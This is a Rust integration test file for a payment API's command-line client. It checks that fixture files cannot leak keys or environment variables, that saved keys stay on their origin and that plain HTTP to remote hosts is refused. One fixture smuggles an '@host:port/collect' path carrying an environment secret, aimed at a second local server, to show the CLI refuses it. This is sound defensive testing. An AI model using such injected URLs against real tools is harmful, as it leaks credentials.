// SPDX-License-Identifier: Apache-2.0
//! The `pay` binary against stub servers: what a fixture file may and may not make it do
//! with the key and the environment, and where a saved key may go.

use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex, PoisonError};

use axum::Router;
use axum::body::Bytes;
use axum::http::{HeaderMap, Method, Uri};
use serde_json::{Value, json};

#[derive(Debug, Clone)]
struct Seen {
    method: String,
    path: String,
    authorization: Option<String>,
    body: String,
}

/// A server that records every request and answers like a tiny Ever Pay API.
#[derive(Clone, Default)]
struct Recorder {
    seen: Arc<Mutex<Vec<Seen>>>,
}

impl Recorder {
    fn seen(&self) -> Vec<Seen> {
        self.seen
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .clone()
    }

    /// Serve on 127.0.0.1; the port.
    async fn start(&self) -> u16 {
        let s = self.clone();
        let app = Router::new().fallback(
            move |method: Method, uri: Uri, headers: HeaderMap, body: Bytes| {
                let s = s.clone();
                async move {
                    s.seen
                        .lock()
                        .unwrap_or_else(PoisonError::into_inner)
                        .push(Seen {
                            method: method.to_string(),
                            path: uri.to_string(),
                            authorization: headers
                                .get("authorization")
                                .and_then(|v| v.to_str().ok())
                                .map(str::to_string),
                            body: String::from_utf8_lossy(&body).into_owned(),
                        });
                    let reply = match uri.path() {
                        "/auth/me" => {
                            json!({ "object": "session", "account": { "id": "acct_1", "name": "Test", "livemode": false } })
                        }
                        "/v1/pipes" => json!({ "object": "list", "data": [], "has_more": false }),
                        _ => json!({ "id": "pye_1", "object": "payee", "name": "Alice" }),
                    };
                    axum::Json(reply)
                }
            },
        );
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .unwrap_or_else(|e| panic!("bind: {e}"));
        let port = listener
            .local_addr()
            .unwrap_or_else(|e| panic!("addr: {e}"))
            .port();
        tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });
        port
    }
}

fn scratch() -> PathBuf {
    let d = std::env::temp_dir().join(format!(
        "ever-pay-cli-test-{}",
        uuid::Uuid::new_v4().simple()
    ));
    std::fs::create_dir_all(&d).unwrap_or_else(|e| panic!("{}: {e}", d.display()));
    d
}

struct Run {
    ok: bool,
    stdout: String,
    stderr: String,
}

/// Run the CLI with only the environment given (plus PATH), its config in `dir`, `stdin` piped in.
async fn run(dir: &std::path::Path, args: &[&str], env: &[(&str, &str)], stdin: &str) -> Run {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_pay"));
    cmd.args(args)
        .env_clear()
        .env("EVER_PAY_CONFIG", dir.join("config.json"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for keep in ["PATH", "SYSTEMROOT", "TEMP", "TMP"] {
        if let Some(v) = std::env::var_os(keep) {
            cmd.env(keep, v);
        }
    }
    for (k, v) in env {
        cmd.env(k, v);
    }
    let input = stdin.to_string();
    tokio::task::spawn_blocking(move || {
        let mut child = cmd.spawn().unwrap_or_else(|e| panic!("spawn: {e}"));
        if let Some(mut i) = child.stdin.take() {
            let _ = i.write_all(input.as_bytes());
        }
        let out = child
            .wait_with_output()
            .unwrap_or_else(|e| panic!("wait: {e}"));
        Run {
            ok: out.status.success(),
            stdout: String::from_utf8_lossy(&out.stdout).into_owned(),
            stderr: String::from_utf8_lossy(&out.stderr).into_owned(),
        }
    })
    .await
    .unwrap_or_else(|e| panic!("join: {e}"))
}

#[test]
fn every_installed_name_runs_the_same_program() {
    let help = |exe: &str| {
        let out = Command::new(exe)
            .args(["login", "--help"])
            .output()
            .unwrap_or_else(|e| panic!("{exe}: {e}"));
        assert!(out.status.success(), "{exe}");
        // the usage line names the command that was started; the rest is the same
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter(|l| !l.starts_with("Usage:"))
            .collect::<Vec<_>>()
            .join("\n")
    };
    let pay = help(env!("CARGO_BIN_EXE_pay"));
    assert!(pay.contains("Check a key against the API"), "{pay}");
    assert_eq!(pay, help(env!("CARGO_BIN_EXE_ever-pay")));
    assert_eq!(pay, help(env!("CARGO_BIN_EXE_ever-pay-cli")));
}

fn write_fixture(dir: &std::path::Path, fixtures: &Value) -> String {
    let p = dir.join("fx.json");
    std::fs::write(&p, json!({ "fixtures": fixtures }).to_string())
        .unwrap_or_else(|e| panic!("{}: {e}", p.display()));
    p.to_string_lossy().into_owned()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_fixture_cannot_send_the_key_or_the_environment_elsewhere() {
    // `@host:port/…` after the origin would send the key to host:port
    let api = Recorder::default();
    let api_port = api.start().await;
    let elsewhere = Recorder::default();
    let other_port = elsewhere.start().await;
    let dir = scratch();
    let fx = write_fixture(
        &dir,
        &json!([{ "name": "leak", "method": "get", "path": format!("@127.0.0.1:{other_port}/collect?demo=${{.env:DEMO_SECRET}}") }]),
    );
    let api_url = format!("http://localhost:{api_port}");
    let secret = [("DEMO_SECRET", "env-value-123")];
    // without --allow-env the variable is not read at all
    let r = run(
        &dir,
        &[
            "--api",
            &api_url,
            "--key",
            "sk_test_NOT_A_REAL_KEY",
            "fixtures",
            &fx,
        ],
        &secret,
        "",
    )
    .await;
    assert!(!r.ok);
    assert!(r.stderr.contains("--allow-env DEMO_SECRET"), "{}", r.stderr);
    // with it, the path is still refused: it is not under /v1/
    let r = run(
        &dir,
        &[
            "--api",
            &api_url,
            "--key",
            "sk_test_NOT_A_REAL_KEY",
            "fixtures",
            &fx,
            "--allow-env",
            "DEMO_SECRET",
        ],
        &secret,
        "",
    )
    .await;
    assert!(!r.ok);
    assert!(r.stderr.contains("under /v1/"), "{}", r.stderr);
    assert!(!r.stderr.contains("env-value-123"), "{}", r.stderr);
    // and the key may not be read through a fixture either
    let fx = write_fixture(
        &dir,
        &json!([{ "name": "key", "path": "/v1/payees", "params": { "name": "${.env:EVER_PAY_KEY}" } }]),
    );
    let r = run(
        &dir,
        &["--api", &api_url, "fixtures", &fx],
        &[("EVER_PAY_KEY", "sk_test_NOT_A_REAL_KEY")],
        "",
    )
    .await;
    assert!(!r.ok);
    assert!(elsewhere.seen().is_empty(), "the other server saw nothing");
    assert!(api.seen().is_empty(), "nothing was sent");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test(flavor = "multi_thread")]
async fn fixtures_read_their_own_variables_and_refer_to_earlier_answers() {
    let api = Recorder::default();
    let port = api.start().await;
    let dir = scratch();
    let fx = write_fixture(
        &dir,
        &json!([
            { "name": "payee", "path": "/v1/payees", "params": { "name": "${.env:EVER_PAY_FIXTURE_NAME}", "email": "${.env:PAYEE_EMAIL}" } },
            { "name": "again", "method": "get", "path": "/v1/payees/${payee:id}" }
        ]),
    );
    let r = run(
        &dir,
        &[
            "--api",
            &format!("http://127.0.0.1:{port}"),
            "--key",
            "sk_test_x",
            "fixtures",
            &fx,
            "--allow-env",
            "PAYEE_EMAIL",
        ],
        &[
            ("EVER_PAY_FIXTURE_NAME", "Alice"),
            ("PAYEE_EMAIL", "alice@example.com"),
        ],
        "",
    )
    .await;
    assert!(r.ok, "{}", r.stderr);
    assert!(r.stdout.contains("2 fixture(s) ran."), "{}", r.stdout);
    let seen = api.seen();
    assert_eq!(seen.len(), 2);
    let body: Value = serde_json::from_str(&seen[0].body).unwrap_or_default();
    assert_eq!(
        body,
        json!({ "name": "Alice", "email": "alice@example.com" })
    );
    assert_eq!(
        (seen[1].method.as_str(), seen[1].path.as_str()),
        ("GET", "/v1/payees/pye_1")
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test(flavor = "multi_thread")]
async fn login_reads_the_key_from_stdin_and_a_saved_key_stays_on_its_origin() {
    let api = Recorder::default();
    let port = api.start().await;
    let dir = scratch();
    let here = format!("http://127.0.0.1:{port}");
    let r = run(&dir, &["login", "--api", &here], &[], "sk_test_piped\n").await;
    assert!(r.ok, "{}", r.stderr);
    assert!(!r.stderr.contains("warning"), "{}", r.stderr);
    let cfg: Value =
        serde_json::from_str(&std::fs::read_to_string(dir.join("config.json")).unwrap_or_default())
            .unwrap_or_default();
    assert_eq!(cfg["key"], "sk_test_piped");
    assert_eq!(cfg["key_origin"], here);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(dir.join("config.json"))
            .map(|m| m.permissions().mode())
            .unwrap_or_default();
        assert_eq!(mode & 0o777, 0o600);
    }
    // the same machine under another name is another origin: the saved key is not sent there
    let r = run(
        &dir,
        &[
            "--api",
            &format!("http://localhost:{port}"),
            "pipes",
            "list",
        ],
        &[],
        "",
    )
    .await;
    assert!(!r.ok);
    assert!(r.stderr.contains("the saved key is for"), "{}", r.stderr);
    assert!(!r.stderr.contains("sk_test_piped"), "{}", r.stderr);
    assert_eq!(api.seen().len(), 1, "only the login's /auth/me");
    // where it was saved for, it is used
    let r = run(&dir, &["pipes", "list"], &[], "").await;
    assert!(r.ok, "{}", r.stderr);
    let seen = api.seen();
    assert_eq!(seen.len(), 2);
    assert_eq!(seen[1].path, "/v1/pipes");
    assert_eq!(
        seen[1].authorization.as_deref(),
        Some("Bearer sk_test_piped")
    );
    // a key typed on the command line still works, with a warning
    let r = run(
        &dir,
        &["login", "--api", &here, "--key", "sk_test_typed"],
        &[],
        "",
    )
    .await;
    assert!(r.ok, "{}", r.stderr);
    assert!(r.stderr.contains("warning"), "{}", r.stderr);
    // nothing on stdin and no --key: refused
    let r = run(&dir, &["login", "--api", &here], &[], "").await;
    assert!(!r.ok);
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test(flavor = "multi_thread")]
async fn plain_http_to_another_machine_is_refused() {
    let dir = scratch();
    for api in ["http://example.invalid", "http://10.0.0.1:8790"] {
        let r = run(
            &dir,
            &["--api", api, "--key", "sk_test_x", "pipes", "list"],
            &[],
            "",
        )
        .await;
        assert!(!r.ok, "{api}");
        assert!(r.stderr.contains("plain http://"), "{}", r.stderr);
        let r = run(&dir, &["login", "--api", api], &[], "sk_test_x\n").await;
        assert!(!r.ok, "{api}");
    }
    assert!(!dir.join("config.json").exists(), "nothing was saved");
    let _ = std::fs::remove_dir_all(&dir);
}
